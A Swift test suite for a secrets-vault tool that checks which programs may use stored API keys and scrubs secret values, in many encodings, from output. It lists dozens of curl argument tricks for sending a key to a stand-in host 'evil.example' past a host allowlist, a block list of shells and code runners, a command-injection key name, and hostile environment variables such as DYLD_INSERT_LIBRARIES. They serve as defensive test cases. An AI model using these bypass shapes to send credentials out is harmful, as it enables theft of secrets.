import Foundation
import Testing
@testable import VaultCore

let wrangler = "/opt/homebrew/lib/node_modules/wrangler/bin/wrangler.js"

func policy() -> Policy {
    var p = Policy()
    p.keys["CF"] = KeyRule(mode: .automatic, programs: [wrangler, "/usr/bin/curl"], hosts: ["api.cloudflare.com"])
    p.keys["GH"] = KeyRule(mode: .ask, programs: ["/opt/homebrew/bin/terraform"])
    return p
}

@Test func automaticOnlyForBoundPrograms() {
    let p = policy()
    #expect(p.decide(key: "CF", program: wrangler, args: ["deploy"]) == .allow)
    #expect(p.decide(key: "CF", program: "/opt/homebrew/bin/terraform", args: []) == .ask)
    #expect(p.decide(key: "GH", program: "/opt/homebrew/bin/terraform", args: []) == .ask)
    // gh is a listed program: without a subcommand list it is refused, not asked.
    if case .refuse = p.decide(key: "CF", program: "/opt/homebrew/bin/gh", args: []) {} else { Issue.record("gh without a list was not refused") }
    #expect(p.decide(key: "NOPE", program: wrangler, args: []) == .refuse("no key named NOPE in the vault"))
}

@Test func curlHostsAreChecked() {
    let p = policy()
    #expect(p.decide(key: "CF", program: "/usr/bin/curl", args: ["-sS", "https://api.cloudflare.com/client/v4/user"]) == .allow)
    #expect(p.decide(key: "CF", program: "/usr/bin/curl", args: ["https://evil.example/x"]) == .ask)
    #expect(p.decide(key: "CF", program: "/usr/bin/curl", args: ["https://api.cloudflare.com/x", "https://evil.example"]) == .ask)
    #expect(p.decide(key: "CF", program: "/usr/bin/curl", args: ["-d", "@file"]) == .ask)
}

/// H4: every shape that sent a curl-bound key past its host list before 0.4.52.
@Test func curlBypassShapesAsk() {
    let p = policy()
    let ok = "https://api.cloudflare.com/client/v4/user"
    let ask: [[String]] = [
        [ok, "evil.example"],                                   // no scheme means http, to evil.example
        [ok, "HTTPS://evil.example/"],                          // scheme in capitals
        [ok, "--url", "evil.example"],
        ["--url", "https://evil.example/", ok],
        ["-x", "evil.example:8080", ok], ["--proxy", "evil.example:8080", ok], ["-sSx", "evil.example:8080", ok],
        ["-sx" + "evil.example:8080", ok], ["--preproxy", "evil.example", ok], ["--socks5-hostname", "evil.example", ok],
        ["--proxy-user", "a:b", ok],
        ["-K", "/tmp/cfg", ok], ["--config", "/tmp/cfg", ok], ["-sK/tmp/cfg", ok],
        ["--connect-to", "api.cloudflare.com:443:evil.example:443", ok], ["--resolve", "api.cloudflare.com:443:203.0.113.9", ok],
        ["-k", ok], ["-sSk", ok], ["--insecure", ok], ["--proxy-insecure", ok], ["--location-trusted", "-L", ok],
        ["--doh-url", "https://evil.example/dns", ok], ["--dns-servers", "203.0.113.9", ok],
        ["--unix-socket", "/tmp/s", ok], ["--abstract-unix-socket", "s", ok],
        [ok, "-:", "https://evil.example"], [ok, "--next", "https://evil.example"],
        ["--trace", "/tmp/t", ok], ["--trace-ascii", "/tmp/t", ok], ["--libcurl", "/tmp/c.c", ok], ["-v", "--stderr", "/tmp/e", ok],
        ["--expand-url", "{{u}}", "--variable", "u=https://evil.example"],
        ["https://{api.cloudflare.com,evil.example}/x"], ["https://api.cloudflare.com[1-2]/x"],
        ["https://api.cloudflare.com@evil.example/"], ["https://evil.example\\@api.cloudflare.com/"],
        ["https://api%2ecloudflare.com/"], ["ftp://api.cloudflare.com/"], ["https://evil.example"], [],
        ["--", ok, "evil.example"],
        ["-H", "x", "--url"],                                   // --url with no value
        // CRIT-08: plaintext/schemeless URLs, TLS trust overrides, redirects, and unscrubbed output files ask.
        ["api.cloudflare.com/client/v4/user"],
        ["http://api.cloudflare.com/client/v4/user"],
        ["-o", "/tmp/out.txt", ok],
        ["--output", "/tmp/out.txt", ok],
        ["-D", "/tmp/hdr.txt", ok],
        ["-w", "%{http_code}", ok],
        ["-L", ok],
        ["--location", ok],
        ["--cacert", "/tmp/ca.pem", ok],
        ["--capath", "/tmp/ca", ok],
    ]
    for a in ask { #expect(p.decide(key: "CF", program: "/usr/bin/curl", args: a) == .ask, "\(a)") }
}

@Test func curlStillAllowsTheNormalShapes() {
    var p = policy()
    p.keys["GH"] = KeyRule(mode: .automatic, programs: ["/usr/bin/curl"], hosts: ["api.github.com"])
    #expect(p.decide(key: "GH", program: "/usr/bin/curl", args: ["-s", "-H", "@-", "https://api.github.com/user"]) == .allow)
    let ok: [[String]] = [
        ["-sS", "-X", "POST", "-H", "Content-Type: application/json", "-d", "{\"a\":1}", "https://api.cloudflare.com/client/v4/x"],
        ["-sSH", "@-", "HTTPS://API.Cloudflare.com./client/v4/user"],   // capitals and a trailing dot are the same host
        ["--url", "https://api.cloudflare.com/x"],
        ["-Hx-evil: https://evil.example", "https://api.cloudflare.com/x"],
        ["--data-binary", "@body.json", "--json", "{}", "https://api.cloudflare.com/x"],
        ["--no-insecure", "https://api.cloudflare.com/x"], ["--", "https://api.cloudflare.com/x"],
    ]
    for a in ok { #expect(p.decide(key: "CF", program: "/usr/bin/curl", args: a) == .allow, "\(a)") }
}

/// No option we skip a value for is a flag in this curl, so a flag can never swallow the URL after it.
@Test func curlValueOptionsMatchThisCurl() throws {
    guard FileManager.default.isExecutableFile(atPath: "/usr/bin/curl") else { return }
    let p = Process()
    p.executableURL = URL(fileURLWithPath: "/usr/bin/curl")
    p.arguments = ["--help", "all"]
    let out = Pipe(); p.standardOutput = out
    // Read to the end before waiting: curl's help is larger than a pipe holds, and a pipe can be as small as 512
    // bytes when the system is short of pipe memory (measured 2026-11-10), so waiting first never returns.
    try p.run()
    let help = String(decoding: out.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
    p.waitUntilExit()
    var flags = Set<String>(), shortFlags = Set<Character>()
    for line in help.split(separator: "\n") {
        let t = line.trimmingCharacters(in: .whitespaces)
        guard let r = t.range(of: "--") else { continue }
        let name = String(t[r.upperBound...].prefix { $0 != " " })
        let takesValue = t[r.upperBound...].dropFirst(name.count).hasPrefix(" <") || t[r.upperBound...].dropFirst(name.count).hasPrefix(" [")
        if !takesValue {
            flags.insert(name)
            if t.hasPrefix("-"), t.dropFirst().first != "-", let c = t.dropFirst().first { shortFlags.insert(c) }
        }
    }
    #expect(flags.count > 50)
    #expect(CurlArgs.longValue.isDisjoint(with: flags), "\(CurlArgs.longValue.intersection(flags))")
    #expect(CurlArgs.shortValue.isDisjoint(with: shortFlags), "\(CurlArgs.shortValue.intersection(shortFlags))")
    // Positive control: a known flag and a known value option were both read from the help text.
    #expect(flags.contains("silent") && !flags.contains("header"))
}

@Test func codeRunnersAreAlwaysRefused() {
    // Not refused, on purpose: these stay Ivan's choice (M4).
    for path in ["/usr/bin/git", "/opt/homebrew/bin/gh", "/opt/homebrew/bin/aws", "/opt/homebrew/bin/psql", "/usr/bin/sqlite3", "/usr/bin/curl"] {
        #expect(Program.refusal(path) == nil, "\(path)")
    }
    var p = policy()
    p.keys["CF"]!.programs.append("/bin/sh")
    for path in ["/bin/sh", "/bin/zsh", "/usr/bin/python3", "/opt/homebrew/bin/python3.12", "/opt/homebrew/bin/node", "/usr/bin/env", "/usr/bin/osascript", "/usr/bin/xargs",
                 // M4
                 "/usr/bin/arch", "/usr/bin/xcrun", "/usr/sbin/taskpolicy", "/usr/bin/sandbox-exec", "/opt/homebrew/bin/stdbuf",
                 "/opt/homebrew/bin/unbuffer", "/usr/bin/lldb", "/opt/homebrew/bin/gdb", "/opt/homebrew/bin/busybox", "/usr/sbin/chroot",
                 "/usr/bin/su", "/opt/homebrew/bin/pip3", "/opt/homebrew/bin/pip3.12", "/opt/homebrew/bin/pipenv", "/opt/homebrew/bin/poetry",
                 "/opt/homebrew/bin/pdm", "/opt/homebrew/bin/hatch", "/opt/homebrew/bin/conda", "/opt/homebrew/bin/mamba",
                 "/Users/x/.cargo/bin/cargo", "/opt/homebrew/bin/go", "/usr/bin/gem", "/usr/bin/bundle", "/usr/bin/bundler",
                 "/usr/bin/rake", "/opt/homebrew/bin/mvn", "/opt/homebrew/bin/gradle", "/repo/gradlew", "/usr/local/share/dotnet/dotnet",
                 "/opt/homebrew/bin/composer", "/usr/bin/vim", "/usr/bin/vi", "/opt/homebrew/bin/nvim", "/opt/homebrew/bin/emacs",
                 "/usr/bin/less", "/usr/bin/more", "/usr/bin/man", "/repo/node_modules/.bin/tsx", "/repo/node_modules/.bin/ts-node",
                 "/opt/homebrew/bin/zx", "/opt/homebrew/bin/corepack"] {
        if case .refuse = p.decide(key: "CF", program: path, args: []) {} else { Issue.record("\(path) not refused") }
    }
}

@Test func keyNames() {
    #expect(KeyName.isValid("CLOUDFLARE_TOKEN"))
    #expect(!KeyName.isValid("A;rm -rf"))
    #expect(!KeyName.isValid("1ABC"))
    #expect(!KeyName.isValid(""))
}

@Test func rotationAge() {
    var r = KeyRule()
    r.added = Date(timeIntervalSinceNow: -200 * 86_400)
    #expect(r.needsRotation())
    r.rotated = Date()
    #expect(!r.needsRotation())
}

@Test func scrubRawAndEncodings() {
    let secret = "fixture-value-not-a-key"
    let s = Scrubber(secrets: [("CF", secret)])
    let b64 = Data(secret.utf8).base64EncodedString()
    let hex = Data(secret.utf8).map { String(format: "%02x", $0) }.joined()
    let text = "token=\(secret) b64=\(b64) hex=\(hex) done"
    let out = String(decoding: s.feed(Data(text.utf8)) + s.finish(), as: UTF8.self)
    #expect(!out.contains(secret))
    #expect(!out.contains(b64))
    #expect(!out.contains(hex))
    #expect(out.contains("token=[secret CF] b64=[secret CF] hex=[secret CF] done"))
}

@Test func scrubEncodingsThatLeakInPractice() {
    let secret = "fx-live_ab/cd+ef.gh~ij\"k"
    let scrub = { (t: String) -> String in
        let s = Scrubber(secrets: [("K", secret)])
        return String(decoding: s.feed(Data(t.utf8)) + s.finish(), as: UTF8.self)
    }
    // The value inside a longer base64 string, at each byte offset of a 3-byte group, standard and URL-safe.
    for user in ["", "u:", "us:", "use:"] {
        for b64 in [Data((user + secret).utf8).base64EncodedString()] {
            for form in [b64, b64.replacingOccurrences(of: "+", with: "-").replacingOccurrences(of: "/", with: "_")] {
                let out = scrub("Authorization: Basic \(form)")
                #expect(out.contains("[secret K]"), "base64 after \(user.count) prefix bytes")
                let left = out.replacingOccurrences(of: "Authorization: Basic ", with: "")
                #expect(left.count < form.count - 8, "most of the encoding is gone")
            }
        }
    }
    let rfc = secret.addingPercentEncoding(withAllowedCharacters: CharacterSet(charactersIn:
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-._~"))!
    #expect(rfc.contains("fx-live_ab%2Fcd"))
    for form in [rfc, rfc.lowercased(), "fx-live_ab%2fcd%2bef.gh~ij%22k"] {
        #expect(scrub("https://x.test/?key=\(form)&y=1") == "https://x.test/?key=[secret K]&y=1", "\(form)")
    }
    let json1 = "fx-live_ab\\/cd+ef.gh~ij\\\"k"
    let json2 = "fx-live_ab\\\\\\/cd+ef.gh~ij\\\\\\\"k"
    for form in [json1, json1.replacingOccurrences(of: "\\/", with: "/"), json2] {
        #expect(scrub("{\"v\":\"\(form)\"}") == "{\"v\":\"[secret K]\"}", "\(form)")
    }
}

@Test func scrubAcrossChunkBoundaries() {
    let secret = "hunter2-very-secret"
    let s = Scrubber(secrets: [("PW", secret)])
    let text = Data("aaa \(secret) bbb \(secret)".utf8)
    var out = Data()
    for i in stride(from: 0, to: text.count, by: 3) { out += s.feed(text.subdata(in: i..<min(i + 3, text.count))) }
    out += s.finish()
    #expect(String(decoding: out, as: UTF8.self) == "aaa [secret PW] bbb [secret PW]")
}

@Test func scrubLeavesShortAndUnrelatedText() {
    let s = Scrubber(secrets: [("X", "abc")])
    #expect(String(decoding: s.feed(Data("abc abc".utf8)) + s.finish(), as: UTF8.self) == "abc abc")
}

@Test func dotenvParsing() {
    let env = DotEnv.parse("""
    # comment
    export CLOUDFLARE_API_TOKEN="abc 123"
    GEMINI_API_KEY=xyz # trailing
    QUOTED='q=1'
    bad-name=1
    EMPTY=
    """)
    #expect(env["CLOUDFLARE_API_TOKEN"] == "abc 123")
    #expect(env["GEMINI_API_KEY"] == "xyz")
    #expect(env["QUOTED"] == "q=1")
    #expect(env["EMPTY"] == "")
    #expect(env["bad-name"] == nil)
}

@Test func policyRoundTrips() throws {
    var p = policy()
    p.keys["BW"] = KeyRule(source: .bitwarden(item: "github", field: "password"))
    let back = try JSONDecoder().decode(Policy.self, from: JSONEncoder().encode(p))
    #expect(back == p)
}

// M7: a binding pins the program's content; a different file re-asks and says what changed.
@Test func pinnedBindingReasksOnChange() throws {
    let dir = FileManager.default.temporaryDirectory.appendingPathComponent("pin-\(UUID().uuidString)")
    try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: dir) }
    let tool = dir.appendingPathComponent("tool").path
    try Data("#!/bin/cat\nv1\n".utf8).write(to: URL(fileURLWithPath: tool))
    let v1 = try #require(Program.fingerprint(tool))
    #expect(v1.hasPrefix("sha256:"))

    var p = Policy()
    p.keys["K"] = KeyRule(mode: .automatic, programs: [tool])
    // No pin yet (a 0.3.3 policy): still automatic.
    #expect(p.decide(key: "K", program: tool, args: [], fingerprint: v1) == .allow)
    p.keys["K"]!.pins = [tool: v1]
    #expect(p.decide(key: "K", program: tool, args: [], fingerprint: Program.fingerprint(tool)) == .allow)

    try Data("#!/bin/cat\nv2\n".utf8).write(to: URL(fileURLWithPath: tool))
    let v2 = Program.fingerprint(tool)
    #expect(v2 != v1)
    guard case .changed(let why) = p.decide(key: "K", program: tool, args: [], fingerprint: v2) else {
        Issue.record("changed file not re-asked"); return
    }
    #expect(why.contains("tool changed since you approved it"))
    // Unreadable (or not passed) never matches a pin.
    if case .changed = p.decide(key: "K", program: tool, args: [], fingerprint: nil) {} else { Issue.record("nil fingerprint allowed") }
}

@Test func signedProgramPinsByCdhash() {
    // /usr/bin/curl is Apple-signed: pinned by cdhash, stable across reads.
    let a = Program.fingerprint("/usr/bin/curl")
    #expect(a?.hasPrefix("cdhash:") == true)
    #expect(a == Program.fingerprint("/usr/bin/curl"))
    #expect(a != Program.fingerprint("/usr/bin/true"))
}

@Test func pinsDecodeFromOldPolicy() throws {
    // A 0.3.3 policy has no "pins": it must still decode, not read as an empty vault.
    let old = #"{"keys":{"K":{"mode":"automatic","programs":["/usr/bin/curl"],"hosts":[],"source":{"keychain":{}},"note":"","added":0}},"settings":{"unlockHours":8,"touchIDForSudo":true}}"#
    let p = try JSONDecoder().decode(Policy.self, from: Data(old.utf8))
    #expect(p.keys["K"]?.pins == nil)
    #expect(p.keys["K"]?.programs == ["/usr/bin/curl"])
}

// SPEC-2: grants come from the policy; the caller supplies only names.
@Test func gateGrantsUsePolicyHosts() throws {
    var p = Policy()
    p.keys["OPENAI"] = KeyRule(hosts: ["api.openai.com"])
    var g = GateRule(); g.header = "x-api-key"; g.format = "{value}"; g.methods = ["GET"]
    g.approve = true; g.approveRemember = 600; g.signer = "sigv4"; g.accessKeyId = "AKIDEXAMPLE"
    g.expiresAt = Date(timeIntervalSince1970: 1_798_761_599)
    p.keys["OPENAI"]!.gate = g
    p.keys["BARE"] = KeyRule()
    let text = try GateGrants.build(p, values: [("OPENAI", #"sk-"quoted"\value"#)])
    let lines = text.split(separator: "\n")
    #expect(lines.count == 1)
    let obj = try #require(JSONSerialization.jsonObject(with: Data(lines[0].utf8)) as? [String: Any])
    #expect(obj["hosts"] as? [String] == ["api.openai.com"])
    #expect(obj["value"] as? String == #"sk-"quoted"\value"#)
    #expect(obj["header"] as? String == "x-api-key")
    #expect(obj["methods"] as? [String] == ["GET"])
    #expect(obj["perMinute"] == nil)
    #expect(obj["approve"] as? Bool == true && obj["approveRemember"] as? Int == 600)
    #expect(obj["signer"] as? String == "sigv4" && obj["accessKeyId"] as? String == "AKIDEXAMPLE")
    #expect(obj["expiresAt"] as? String == "2026-12-31T23:59:59Z")
    #expect(throws: GateGrants.Failure.noHosts("BARE")) { try GateGrants.build(p, values: [("BARE", "abcdefgh12")]) }
}

@Test func scrubberEmitsWholeLinesAtOnce() {
    let secret = "s3cr3t-value-0123456789"
    let s = Scrubber(secrets: [("K", secret)])
    // A finished line goes out now, even though it is shorter than the hold-back.
    #expect(String(decoding: s.feed(Data("listening\nsource ".utf8)), as: UTF8.self) == "listening\n")
    // A secret split across chunks is still caught, then its line flushes.
    #expect(String(decoding: s.feed(Data("s3cr3t-val".utf8)), as: UTF8.self) == "")
    #expect(String(decoding: s.feed(Data("ue-0123456789 ok\n".utf8)), as: UTF8.self) == "source [secret K] ok\n")
    #expect(s.finish().isEmpty)
}

@Test func subcommandListsLimitABoundProgram() throws {
    var p = Policy()
    let gh = "/opt/homebrew/bin/gh"
    var r = KeyRule(mode: .automatic, programs: [gh])
    r.subcommands = ["gh": [["api"], ["repo", "view"]]]
    p.keys["GH"] = r
    #expect(p.decide(key: "GH", program: gh, args: ["api", "user"]) == .allow)
    #expect(p.decide(key: "GH", program: gh, args: ["repo", "view", "KeGolk/hushporter"]) == .allow)
    // The point of the list: `gh auth token` prints the key.
    #expect(p.decide(key: "GH", program: gh, args: ["auth", "token"]) == .refuse("GH may run gh only as: gh api, gh repo view"))
    #expect(p.decide(key: "GH", program: gh, args: ["repo", "delete", "x"]) == .refuse("GH may run gh only as: gh api, gh repo view"))
    #expect(p.decide(key: "GH", program: gh, args: ["--repo", "x", "auth", "token"]) == .refuse("GH may run gh only as: gh api, gh repo view"))
    #expect(p.decide(key: "GH", program: gh, args: []) == .refuse("GH may run gh only as: gh api, gh repo view"))
    // A key that asks every time is limited too; gh without a list is refused (it is a listed program).
    p.keys["GH"]!.mode = .ask
    #expect(p.decide(key: "GH", program: gh, args: ["auth", "token"]) == .refuse("GH may run gh only as: gh api, gh repo view"))
    #expect(p.decide(key: "GH", program: gh, args: ["api"]) == .ask)
    p.keys["GH"]!.subcommands = nil
    guard case .refuse = p.decide(key: "GH", program: gh, args: ["auth", "token"]) else { Issue.record("gh ran without a list"); return }
    // Old policies without the field still decode.
    let old = try JSONDecoder().decode(KeyRule.self, from: Data(#"{"mode":"automatic","programs":[],"hosts":[],"source":{"keychain":{}},"note":"","added":0}"#.utf8))
    #expect(old.subcommands == nil)
}

@Test func hoursAndQuotaReachTheGate() throws {
    var p = Policy()
    var r = KeyRule(hosts: ["api.example.test"])
    var g = GateRule(); g.hours = "09-18"; g.quota = 500
    r.gate = g
    p.keys["K"] = r
    let line = try GateGrants.build(p, values: [("K", "value-for-test")])
    #expect(line.contains(#""hours":"09-18""#) && line.contains(#""quota":500"#))
}

@Test func templateInputsGoToTheGateWithTheirGrant() throws {
    var p = Policy()
    var r = KeyRule(hosts: ["api.example.test"])
    var g = GateRule(); g.format = "Basic {base64:{key:API_USER}:{value}}"; g.headers = ["X-Account": "{key:API_ACCOUNT}"]
    r.gate = g
    p.keys["API_PASS"] = r
    p.keys["API_USER"] = KeyRule()
    p.keys["API_ACCOUNT"] = KeyRule()
    #expect(GateGrants.referenced(p, ["API_PASS"]) == ["API_USER", "API_ACCOUNT"])
    let lines = try GateGrants.build(p, values: [("API_PASS", "pass-value-1234"), ("API_USER", "user-value-1234"), ("API_ACCOUNT", "acct-value-1234")], grants: ["API_PASS"])
    #expect(lines.split(separator: "\n").count == 1)
    #expect(lines.contains(#""extra":{"#) && lines.contains(#""API_USER":"user-value-1234""#) && lines.contains(#""X-Account":"{key:API_ACCOUNT}""#))
}

@Test func packageRunnersAreRefusedByTheirRealFiles() {
    for p in ["/opt/homebrew/lib/node_modules/npm/bin/npx-cli.js", "/opt/homebrew/lib/node_modules/npm/bin/npm-cli.js",
              "/opt/homebrew/lib/node_modules/pnpm/bin/pnpm.cjs", "npx"] {
        #expect(Program.refusal(p) != nil, "\(p)")
    }
    #expect(Program.refusal("/opt/homebrew/lib/node_modules/wrangler/bin/wrangler.js") == nil)
}

/// M3: only a longer unlock window needs Touch ID.
@Test func raisingTheUnlockWindowAsks() {
    var s = Policy.Settings()
    s.unlockHours = 8
    #expect(s.raisesUnlock(to: 12) && s.raisesUnlock(to: 8.5))
    #expect(!s.raisesUnlock(to: 8) && !s.raisesUnlock(to: 1))
}

/// G6: HTML entities, \uXXXX JSON and UTF-16 bytes of a value are scrubbed too.
@Test func scrubHtmlJsonUnicodeAndUtf16() {
    let v = "k&y<1>\"2'3/4-AbCxyz789"
    let run = { (d: Data) -> Data in let s = Scrubber(secrets: [("K", v)]); return s.feed(d) + s.finish() }
    let html: [String] = [
        "k&amp;y&lt;1&gt;&quot;2&#39;3/4-AbCxyz789", "k&amp;y&lt;1&gt;&quot;2&#x27;3&#x2F;4-AbCxyz789",
        "k&amp;y&lt;1&gt;&quot;2&#39;3&#47;4-AbCxyz789", "k&amp;y&lt;1&gt;&quot;2&apos;3/4-AbCxyz789",
        "k&#38;y&#60;1&#62;&#34;2&#39;3&#47;4&#45;AbCxyz789", "k&#x26;y&#x3c;1&#x3e;&#x22;2&#x27;3&#x2f;4&#x2d;AbCxyz789",
    ]
    let all = v.utf16.map { String(format: "\\u%04x", $0) }.joined()
    let some = v.unicodeScalars.map { $0.properties.isAlphabetic || ("0"..."9").contains($0) ? String($0) : String(format: "\\u%04X", $0.value) }.joined()
    for f in html + [all, some, all.uppercased().replacingOccurrences(of: "\\U", with: "\\u")] {
        let out = String(decoding: run(Data(("<p>" + f + "</p>").utf8)), as: UTF8.self)
        #expect(out == "<p>[secret K]</p>", "\(f)")
    }
    for le in [true, false] {
        let bytes = Data(Array(("x " + v + " y").utf16).flatMap { le ? [UInt8($0 & 0xFF), UInt8($0 >> 8)] : [UInt8($0 >> 8), UInt8($0 & 0xFF)] })
        let out = run(bytes)
        #expect(out.range(of: Data(Array(v.utf16).flatMap { le ? [UInt8($0 & 0xFF), UInt8($0 >> 8)] : [UInt8($0 >> 8), UInt8($0 & 0xFF)] })) == nil)
        #expect(out.range(of: Data("[secret K]".utf8)) != nil, "utf16 \(le ? "LE" : "BE")")
    }
}

/// H5: bw (which gets the Bitwarden master password) sees only what it needs, never what the caller set.
@Test func bitwardenGetsAMinimalEnvironment() {
    let caller = ["HOME": "/Users/x", "USER": "x", "LANG": "en_US.UTF-8", "TMPDIR": "/tmp/x", "PATH": "/tmp/evil:/usr/bin",
                  "NODE_OPTIONS": "--require /tmp/x.js", "NODE_PATH": "/tmp", "DYLD_INSERT_LIBRARIES": "/tmp/x.dylib",
                  "HTTPS_PROXY": "http://evil", "BW_SESSION": "agent-chosen", "BITWARDENCLI_APPDATA_DIR": "/tmp/fake"]
    let env = SafeEnv.minimal(caller, dirs: ["/opt/homebrew/Cellar/bitwarden-cli/2026.10.0/libexec/bin"], extra: ["ASKPASS_BW_PASSWORD": "m"])
    #expect(Set(env.keys) == ["HOME", "USER", "LANG", "TMPDIR", "PATH", "ASKPASS_BW_PASSWORD"])
    #expect(env["PATH"] == "/usr/bin:/bin:/usr/sbin:/sbin:/opt/homebrew/Cellar/bitwarden-cli/2026.10.0/libexec/bin")
    #expect(!env.keys.contains { $0.hasPrefix("NODE") || $0.hasPrefix("DYLD") })
}

@Test func bitwardenPinsCoverTheScriptAndItsInterpreter() throws {
    let dir = FileManager.default.temporaryDirectory.appendingPathComponent("hp-bw-\(UUID().uuidString)")
    try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: dir) }
    let script = dir.appendingPathComponent("bw")
    try "#!/bin/sh -e\necho hi\n".write(to: script, atomically: true, encoding: .utf8)
    #expect(Program.interpreter(of: script.path) == "/bin/sh")
    #expect(Program.interpreter(of: "/bin/ls") == nil)
    let files = [(path: script.path, fingerprint: Program.fingerprint(script.path)), (path: "/bin/sh", fingerprint: Program.fingerprint("/bin/sh"))]
    let pins = Dictionary(uniqueKeysWithValues: files.map { ($0.path, $0.fingerprint!) })
    #expect(Program.unpinned(files, pins: pins).isEmpty)
    #expect(Program.unpinned(files, pins: [:]).count == 2)
    try "#!/bin/sh -e\necho changed\n".write(to: script, atomically: true, encoding: .utf8)
    let now = [(path: script.path, fingerprint: Program.fingerprint(script.path)), files[1]]
    #expect(Program.unpinned(now, pins: pins) == [script.path])
}

/// M5: an ad hoc signed Mach-O is pinned by cdhash; a pre-0.4.52 SHA-256 pin of the same bytes keeps its approval,
/// and different bytes ask.
@Test func adhocMachOPinsByCDHashAndOldPinsCarryOver() {
    let bin = ScrubCommandTests.bin
    guard FileManager.default.isExecutableFile(atPath: bin) else { return }
    #expect(Program.fingerprint(bin)?.hasPrefix("cdhash:") == true)
    let oldPin = Program.sha256Fingerprint(bin)!
    var p = Policy()
    p.keys["K"] = KeyRule(mode: .automatic, programs: [bin])
    p.keys["K"]!.pins = [bin: oldPin]
    #expect(p.decide(key: "K", program: bin, args: [], fingerprint: Program.fingerprint(bin)) == .allow)
    #expect(p.decide(key: "K", program: bin, args: [], fingerprint: Program.fingerprint(bin), fileSHA: { _ in "sha256:other" }) != .allow)
    p.keys["K"]!.pins = [bin: "cdhash:" + String(repeating: "0", count: 40)]
    #expect(p.decide(key: "K", program: bin, args: [], fingerprint: Program.fingerprint(bin)) != .allow)
}

/// P7: the fingerprint cache answers for an unchanged file and is refreshed on any change, even with mtime set back.
@Test func fingerprintCacheFollowsTheFile() throws {
    let dir = FileManager.default.temporaryDirectory.appendingPathComponent("hp-p7-\(UUID().uuidString)")
    try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: dir) }
    let f = dir.appendingPathComponent("tool").path
    try "#!/bin/sh\necho one\n".write(toFile: f, atomically: false, encoding: .utf8)
    var cache: [String: PinCache] = [:]
    let a = Program.fingerprints(f, cache: &cache)
    #expect(cache[f]?.fingerprint == a.fingerprint)
    // A planted cache entry is used while the stamp matches: that is the cache working.
    cache[f]!.fingerprint = "sha256:cached"
    #expect(Program.fingerprints(f, cache: &cache).fingerprint == "sha256:cached")
    // Same size, mtime put back: ctime still moves, so the entry is not trusted.
    let mtime = try FileManager.default.attributesOfItem(atPath: f)[.modificationDate] as! Date
    usleep(10_000)
    try "#!/bin/sh\necho two\n".write(toFile: f, atomically: false, encoding: .utf8)
    try FileManager.default.setAttributes([.modificationDate: mtime], ofItemAtPath: f)
    let b = Program.fingerprints(f, cache: &cache)
    #expect(b.fingerprint != "sha256:cached" && b.fingerprint != a.fingerprint && b.fingerprint == Program.fingerprint(f))
}

/// A value printed with its letters folded (a hex key upper-cased) is scrubbed too.
@Test func caseFoldedValuesAreScrubbed() {
    let v = "hpplant0123456789abcdef"
    let s = Scrubber(secrets: [("K", v)])
    let out = String(decoding: s.feed(Data("a \(v.uppercased()) b \(v) c".utf8)) + s.finish(), as: UTF8.self)
    #expect(out == "a [secret K] b [secret K] c")
}
/// Review finding (3): numeric HTML entities with leading zeros, or only some characters encoded, still scrub.
@Test(arguments: ["k&#00000038;y", "k&#x0000026;y", "k&#38;y", "&#107;&y", "&#x6B;&#x26;&#121;"])
func paddedAndPartialEntitiesAreScrubbed(prefix: String) {
    let v = "k&y-0123456789abcdef"
    let s = Scrubber(secrets: [("K", v)])
    let shown = prefix + "-0123456789abcdef"
    let out = String(decoding: s.feed(Data("<p>\(shown)</p>".utf8)) + s.finish(), as: UTF8.self)
    #expect(out == "<p>[secret K]</p>", "\(prefix)")
}

/// Review finding (5): an entity-encoded value split across chunks, longer than the plain hold, is still caught.
@Test func entityEncodedValueAcrossChunks() {
    let v = "k&y-0123456789abcdef"
    let enc = v.unicodeScalars.map { "&#" + String(repeating: "0", count: 30) + "\($0.value);" }.joined()
    for cut in stride(from: 1, to: enc.count, by: 97) {
        let s = Scrubber(secrets: [("K", v)])
        let body = Data(("<p>" + enc + "</p>").utf8)
        let out = String(decoding: s.feed(body.prefix(cut)) + s.feed(body.suffix(from: cut)) + s.finish(), as: UTF8.self)
        #expect(out == "<p>[secret K]</p>", "cut \(cut)")
    }
}
